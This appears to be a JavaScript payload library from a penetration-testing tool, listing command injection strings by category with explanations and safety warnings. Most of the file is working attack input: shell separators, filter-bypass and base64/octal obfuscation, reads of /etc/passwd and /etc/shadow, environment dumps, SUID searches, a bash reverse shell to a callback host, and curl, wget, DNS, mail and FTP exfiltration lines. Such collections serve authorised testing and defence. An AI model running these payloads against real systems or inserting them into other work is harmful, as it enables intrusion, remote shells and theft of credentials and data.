// Command injection payloads. Ones that call back use the tester's own {CALLBACK_HOST}.

const LEAVES_FILE = 'Writes a file on the target. Delete it afterwards and note that you did.'
const SECRET_FILE = 'Returns password hashes. Stop at proof that the file is readable and redact it in your notes.'
const SECRET_VALUES = 'Environment variables often hold passwords and keys. Redact them in your notes.'
const SENDS_DATA = 'Sends data from the target to your callback, where others on the way may see it. Send only a harmless value such as the host name.'
const OPENS_SHELL = 'Gives you a live shell on the target. Get explicit approval first, log what you run, and close it when done.'
const HEAVY_SEARCH = 'Reads the whole disk and can slow a busy server.'

const COMMAND_INJECTION_CATEGORIES = {
  BASIC: 'Basic Injection',
  BLIND: 'Blind Injection',
  FILTER_BYPASS: 'Filter Bypass',
  WINDOWS: 'Windows-Specific',
  LINUX: 'Linux-Specific',
  DATA_EXFILTRATION: 'Data Exfiltration',
  OOB: 'Out-of-Band',
};

const payloads = {
  BASIC: [
    {
      name: 'Semicolon separator',
      description: 'Execute additional command after semicolon',
      payload: `; id`,
      explanation: 'Semicolon terminates the original command and starts a new one.',
    },
    {
      name: 'Pipe to new command',
      description: 'Pipe output to another command',
      payload: `| id`,
      explanation: 'Pipes stdout of the first command to the second command.',
    },
    {
      name: 'Double pipe (OR)',
      description: 'Execute if first command fails',
      payload: `|| id`,
      explanation: 'Executes the right-side command only if the left-side command fails.',
    },
    {
      name: 'Ampersand (background)',
      description: 'Run command in background',
      payload: `& id`,
      explanation: 'Runs both commands; the second executes regardless of first result.',
    },
    {
      name: 'Double ampersand (AND)',
      description: 'Execute if first command succeeds',
      payload: `&& id`,
      explanation: 'Executes the right-side command only if the left-side succeeds.',
    },
    {
      name: 'Backtick substitution',
      description: 'Command substitution using backticks',
      payload: '`id`',
      explanation: 'Backtick syntax causes the shell to execute the enclosed command.',
    },
    {
      name: 'Dollar-paren substitution',
      description: 'POSIX command substitution',
      payload: `$(id)`,
      explanation: 'Modern POSIX-compliant command substitution syntax.',
    },
    {
      name: 'Newline separator',
      description: 'Inject via URL-encoded newline',
      payload: `%0aid`,
      explanation: 'URL-encoded newline (%0a) acts as command separator in shell.',
    },
  ],

  BLIND: [
    {
      name: 'Time-based ping (Unix)',
      description: 'Detect blind injection via delay',
      payload: `; ping -c 5 127.0.0.1`,
      explanation: 'Causes a ~4 second delay confirming blind command injection.',
    },
    {
      name: 'Sleep delay',
      description: 'Pause execution to confirm injection',
      payload: `; sleep 5`,
      explanation: 'sleep command causes measurable response delay.',
    },
    {
      name: 'Time-based ping (Windows)',
      description: 'Windows equivalent of timed delay',
      payload: `& ping -n 5 127.0.0.1`,
      explanation: 'Windows ping with count causes a ~4 second delay.',
    },
    {
      name: 'Waitfor (Windows)',
      description: 'Windows delay that works without a console',
      payload: `& waitfor /T 5 rootbook`,
      explanation: 'Waits 5 seconds for a signal that never comes. The timeout command stops at once when a web server runs it, so it cannot be used here.'
    },
    {
      name: 'Write a marker file',
      warning: LEAVES_FILE,
      description: 'Confirm injection with a file you can check for',
      payload: `; echo rootbook-probe > /tmp/rootbook-probe.txt`,
      explanation: 'Useful when you can read files another way, such as through a path traversal.'
    },
  ],

  FILTER_BYPASS: [
    {
      name: 'String concatenation (Bash)',
      description: 'Bypass blacklists with variable concatenation',
      payload: `; ca$()t /etc/passwd`,
      explanation: 'Empty $() expands to nothing, splitting "cat" to bypass keyword filters.',
    },
    {
      name: 'Quotes bypass',
      description: 'Insert quotes to bypass filters',
      payload: `; c'a't /etc/passwd`,
      explanation: 'Quoted strings in Bash still execute as the command without the quotes.',
    },
    {
      name: 'Backslash bypass',
      description: 'Escape characters to bypass filters',
      payload: `; c\\at /etc/passwd`,
      explanation: 'Backslash escapes the next character but the command still runs.',
    },
    {
      name: 'Base64 encoded payload',
      description: 'Encode command to avoid detection',
      payload: `; echo aWQ= | base64 -d | sh`,
      explanation: 'Decodes and executes base64-encoded "id" to bypass string filters.',
    },
    {
      name: 'Wildcard bypass',
      description: 'Use a glob pattern in the program path',
      payload: `; /???/c[a]t /etc/passwd`,
      explanation: 'The shell expands the pattern to /bin/cat, so the word cat never appears in the input.'
    },
    {
      name: 'IFS separator bypass',
      description: 'Use IFS variable as command separator',
      payload: '; cat${IFS}/etc/passwd',
      explanation: 'IFS (Internal Field Separator) variable defaults to whitespace and can replace spaces.',
    },
    {
      name: 'Octal encoding',
      description: 'Write the command as octal numbers for printf',
      payload: `; printf '\\151\\144' | sh`,
      explanation: 'Octal for "id", piped to a shell. Unlike hex escapes, octal works in every sh.'
    },
  ],

  WINDOWS: [
    {
      name: 'Whoami',
      description: 'Get current user on Windows',
      payload: `& whoami`,
      explanation: 'Reveals the user running the web server process on Windows.',
    },
    {
      name: 'System info',
      description: 'Dump system information',
      payload: `& systeminfo`,
      explanation: 'Retrieves detailed OS and hardware information.',
    },
    {
      name: 'List users',
      description: 'Enumerate local user accounts',
      payload: `& net user`,
      explanation: 'Lists all local users on the Windows machine.',
    },
    {
      name: 'Directory listing',
      description: 'List contents of a directory',
      payload: `& dir C:\\`,
      explanation: 'Lists files and folders in the root of the C: drive.',
    },
    {
      name: 'Environment variables',
      warning: SECRET_VALUES,
      description: 'Dump environment variables',
      payload: `& set`,
      explanation: 'Shows all environment variables including sensitive config values.',
    },
    {
      name: 'PowerShell callback',
      description: 'Request your callback with PowerShell',
      payload: `& powershell -c "Invoke-WebRequest -UseBasicParsing http://{CALLBACK_HOST}/cmdi-probe"`,
      explanation: 'Confirms command execution and outbound web access without saving a file on the target.'
    },
    {
      name: 'Firewall state',
      description: 'Read the Windows Firewall settings',
      payload: `& netsh advfirewall show allprofiles state`,
      explanation: 'Shows whether the firewall is on for each profile. It changes nothing.'
    },
  ],

  LINUX: [
    {
      name: 'Current user (id)',
      description: 'Get current user and group info',
      payload: `; id`,
      explanation: 'Reveals user ID, group ID and supplementary groups.',
    },
    {
      name: 'Read /etc/passwd',
      description: 'Dump user account information',
      payload: `; cat /etc/passwd`,
      explanation: 'Reads the password file listing all system accounts.',
    },
    {
      name: 'Read /etc/shadow (root)',
      warning: SECRET_FILE,
      description: 'Read hashed passwords (requires root)',
      payload: `; cat /etc/shadow`,
      explanation: 'Shadow file contains password hashes — only readable by root.',
    },
    {
      name: 'Network interfaces',
      description: 'Display network interfaces',
      payload: `; ip addr || ifconfig -a`,
      explanation: 'Lists all network interfaces and their IP addresses.',
    },
    {
      name: 'List cron jobs',
      description: 'Show scheduled cron tasks',
      payload: `; crontab -l`,
      explanation: 'Shows scheduled tasks which may reveal credentials or scripts.',
    },
    {
      name: 'Find SUID binaries',
      warning: HEAVY_SEARCH,
      description: 'Find setuid binaries for privilege escalation',
      payload: `; find / -perm -u=s -type f 2>/dev/null`,
      explanation: 'SUID binaries can often be leveraged for privilege escalation.',
    },
    {
      name: 'Reverse shell (bash)',
      warning: OPENS_SHELL,
      description: 'Open a shell back to your listener',
      payload: `; bash -c 'bash -i >& /dev/tcp/{CALLBACK_HOST}/4444 0>&1'`,
      explanation: 'Connects to your listener on port 4444. The outer bash is needed because /dev/tcp does not exist in plain sh.'
    },
  ],

  DATA_EXFILTRATION: [
    {
      name: 'HTTP request with curl',
      warning: SENDS_DATA,
      description: 'Send the host name in a web request',
      payload: `; curl "http://{CALLBACK_HOST}/?h=$(hostname | base64)"`,
      explanation: 'Shows that data can leave over HTTP, using a value that is safe to send.'
    },
    {
      name: 'DNS lookup',
      warning: SENDS_DATA,
      description: 'Send the host name in a DNS lookup',
      payload: `; nslookup "$(hostname).{CALLBACK_HOST}"`,
      explanation: 'Works even when only DNS can leave the network. Your callback must log DNS queries.'
    },
    {
      name: 'Email',
      warning: SENDS_DATA,
      description: 'Send the host name by email',
      payload: `; hostname | mail -s "cmdi probe" tester@{CALLBACK_HOST}`,
      explanation: 'Shows whether the server can send mail out. Needs a mail program and a mailbox on your callback.'
    },
    {
      name: 'FTP',
      warning: SENDS_DATA,
      description: 'Send the host name as an FTP file name',
      payload: `; curl "ftp://{CALLBACK_HOST}/$(hostname)"`,
      explanation: 'The requested file name shows up in your FTP server log. Nothing is uploaded.'
    },
    {
      name: 'HTTP POST with wget',
      warning: SENDS_DATA,
      description: 'Send the host name in a POST body',
      payload: `; wget -qO- --post-data="h=$(hostname)" "http://{CALLBACK_HOST}/probe"`,
      explanation: 'For targets without curl, or filters that only check addresses.'
    },
  ],

  OOB: [
    {
      name: 'DNS lookup OOB',
      description: 'Trigger DNS lookup for OOB detection',
      payload: `; nslookup {CALLBACK_HOST}`,
      explanation: 'Performs DNS lookup — visible in DNS server logs for OOB confirmation.',
    },
    {
      name: 'Curl HTTP OOB',
      description: 'HTTP request for out-of-band confirmation',
      payload: `; curl http://{CALLBACK_HOST}/oob`,
      explanation: 'Sends HTTP request to confirm blind RCE via server logs.',
    },
    {
      name: 'Command substitution OOB',
      description: 'For input that lands inside a quoted argument',
      payload: `$(curl http://{CALLBACK_HOST}/oob)`,
      explanation: 'Runs inside double quotes, where a semicolon would be plain text.'
    },
    {
      name: 'Ping OOB',
      description: 'ICMP ping for out-of-band detection',
      payload: `; ping -c 1 {CALLBACK_HOST}`,
      explanation: 'Sends ICMP echo to confirm code execution without direct output.',
    },
  ],
};

export function getAllCategories() {
  return Object.entries(COMMAND_INJECTION_CATEGORIES).map(([key, label]) => ({
    key,
    label,
  }));
}

export function getPayloadsByCategory(categoryKey) {
  return payloads[categoryKey] || [];
}

export const QUICK_TEST_PAYLOADS = [
  '; id',
  '| id',
  '&& id',
  '`id`',
  '$(id)',
  '; sleep 5',
  '& ping -n 5 127.0.0.1',
  '; echo vulnerable',
];
